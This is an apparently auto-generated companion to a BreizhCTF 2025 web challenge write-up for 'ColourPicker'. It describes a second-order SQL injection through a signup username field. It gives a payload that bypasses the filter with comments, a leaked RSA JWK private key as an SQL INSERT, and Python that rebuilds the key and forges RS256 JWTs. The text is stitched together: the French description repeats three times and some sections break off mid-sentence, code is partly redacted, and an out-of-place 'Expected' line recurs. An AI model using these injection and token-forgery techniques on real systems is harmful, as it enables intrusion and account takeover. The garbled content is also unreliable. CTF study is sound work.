# ColourPicker

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E3E7D3405F9C85DA`
> Repository: BreizhCTF/breizhctf-2025
> Original path: web/colourpicker/solve/WRITEUP.md
> Source: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/web/colourpicker/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Breizhctf 2025
**Difficulty:** 

## Description

En jouant un peu avec les différents champs à l'inscription, on identifie une liste bloquante sur certains caractères ou mots dans le nom de l'utilisateur. Cette piste nous oriente sur un potentiel risque d'injection. A l'aide de tests plus ou moins exhaustifs, on identifie la liste suivante : En orientant nos recherches vers une injection SQL, on peut bypasser les filtres et encoder nos espaces à l'aide d'un commentaire multiligne: /*_*/. Les quotes simples ' sont les seules autorisées, et les débuts de commentaires /* également. On essaie donc de s'inscrire avec le payload '/*_*/UNION/*_*/SELECT/*_*/5*5/*. On identifie ainsi une Second Order SQL injection, réflété dans le footer de la page

## Concept

En jouant un peu avec les différents champs à l'inscription, on identifie une liste bloquante sur certains caractères ou mots dans le nom de l'utilisateur. Cette piste nous oriente sur un potentiel risque d'injection. A l'aide de tests plus ou moins exhaustifs, on identifie la liste suivante : En orientant nos recherches vers une injection SQL, on peut bypasser les filtres et encoder nos espaces à l'aide d'un commentaire multiligne: /*_*/. Les quotes simples ' sont les seules autorisées, et les débuts de commentaires /* également. On essaie donc de s'inscrire avec le payload '/*_*/UNION/*_*/SELECT/*_*/5*5/*. On identifie ainsi une Second Order SQL injection, réflété dans le footer de la page

## Objective

Reproduce the documented solution for ColourPicker and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Résolution
- Résolution (command 2)

## Tools

python

## Phases

### exploitation: Résolution

En jouant un peu avec les différents champs à l'inscription, on identifie une liste bloquante sur certains caractères ou mots dans le nom de l'utilisateur. Cette piste nous oriente sur un potentiel risque d'injection. A l'aide de tests plus ou moins exhaustifs, on identifie la liste suivante : En orientant nos recherches vers une injection SQL, on peut bypasser les filtres et encoder nos espaces à l'aide d'un commentaire multiligne: /*_*/. Les quotes simples ' sont les seules autorisées, et les

Documented artifact:
INSERT INTO jwt_keys (kid, kty, p, q, d, e,n ,qi, dp, dq) VALUES (
    'default',
    'RSA',
    '9CgncwPxNHq5UrfwoOehxxS9KP2cGHIOHBNdhQ1_JstaMRCXiTQSmGdCWBRKpgVTlVuC-BnTnfv8_iAsMWQ62w',
    '0jmpPEaBvRWdGnMA3Ze8LRy7BRgp1EZ9arE3eet-9mWdIjlLQkbRq_s4W_B701XCvog3R4AYJicZBD6pMwX8OQ',
    'RDt9YficFR77ffWSe2pUoASMpj385D9G7ZACsw4cArrZZmeuvAhkPFZIhGBSqp_BJSLSKn5gDLevvxYMJ1B_a0YrGbdSl5KnkQA4Bqy5bQplgbseKrc1dUZ99OTH6pRVfCX3r_jYRVlz95FJFWe_tPrN6GZi_UJG4mhikCztTlE',
    'AQAB',
    'yH_utSCKoawZ0GCbMpgWbruhrjxvReqGshuS5lUW1wVcofKs4e2pKenD0MPatNtHQYGR-_0i_KJDIkKiV2cvydM4Fx7LWU3Q-rN49b_sw4XqjuE2v5HuAUIwF4wBCBR90ZcIEZv_SMprjxGNFnbX5h0CuKIlj8VVGsx9t3CHrsM',
    'und1FyMS6r8Alb9SFTCkmy_yzGOrhPU2tcG0HtsZpuNwZTzb5w5SyIQi1HtX7iPimDXXTtusLuUxTKIDlmO5qg',
    'mkDoM40xDePfQ_h8KVxOZFWg8M3RmcwtR-WgNxiA1cSyFb-SzZc9jFXon3cqdlt1JC6tvwuqG-0BOJig8w-M8w',
    'xvJkkzNScmPy8mXlas---J5Y6uBMLaSr6f1eN9ZCp-HQC-RWsZkdsfkkA_YY6Q4fJ3r3fYXe1LRpe1flffDrGQ'
);

**Expected:** [" ", '"', "", "script", "=", ";", "-", "--", "/**/"]

### exploitation: Résolution (command 2)

En jouant un peu avec les différents champs à l'inscription, on identifie une liste bloquante sur certains caractères ou mots dans le nom de l'utilisateur. Cette piste nous oriente sur un potentiel risque d'injection. A l'aide de tests plus ou moins exhaustifs, on identifie la liste suivante : En orientant nos recherches vers une injection SQL, on peut bypasser les filtres et encoder nos espaces à l'aide d'un commentaire multiligne: /*_*/. Les quotes simples ' sont les seules autorisées, et les

```python
import jwt
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa

def jwk_to_pem(
    p: str, q: str, d: str, e: str, n: str, qi: str, dp: str, dq: str
) -> str:
    """Convert a RSA key from JWK format to PEM"""

    def b64_to_int(value: str) -> int:
        """Convert Base64 encoded value to Int"""
        return int.from_bytes(urlsafe_b64decode(value + "=="), "big")

    # Construct the RSA private key
    private_key = <REDACTED_SECRET>
        p=b64_to_int(p),
        q=b64_to_int(q),
        d=b64_to_int(d),
        dmp1=b64_to_int(dp),
        dmq1=b64_to_int(dq),
        iqmp=b64_to_int(qi),
        public_numbers=rsa.RSAPublicNumbers(e=b64_to_int(e), n=b64_to_int(n)),
    ).private_key()

    # Serialize the private key to PEM format
    pem = private_key.private_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PrivateFormat.PKCS8,
        encryption_algorithm=serialization.NoEncryption(),
    )

    return pem.decode("utf-8")

def generate_jwt(payload: str, private_key: str) -> str:
    """Generate a valid JWT based on a given payload an private key"""
    now = int(time.time())
    json = {
        "user_id": 1,
        "colour": payload,
        "iat": now,
        "exp": now + 60 * 60 * 2,
    }
    # Encode the JWT
    token = <REDACTED_SECRET>
        json,
        private_key,
        algorithm="RS256",
        headers={"kid": "default"},
    )
    return token
```

**Expected:** [" ", '"', "", "script", "=", ";", "-", "--", "/**/"]

## Source

- Repository: `BreizhCTF/breizhctf-2025`
- Path: `web/colourpicker/solve/WRITEUP.md`
- Commit: `a01a4f3b2a3c6df7f89a9176078272046fc1e118`
- URL: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/web/colourpicker/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
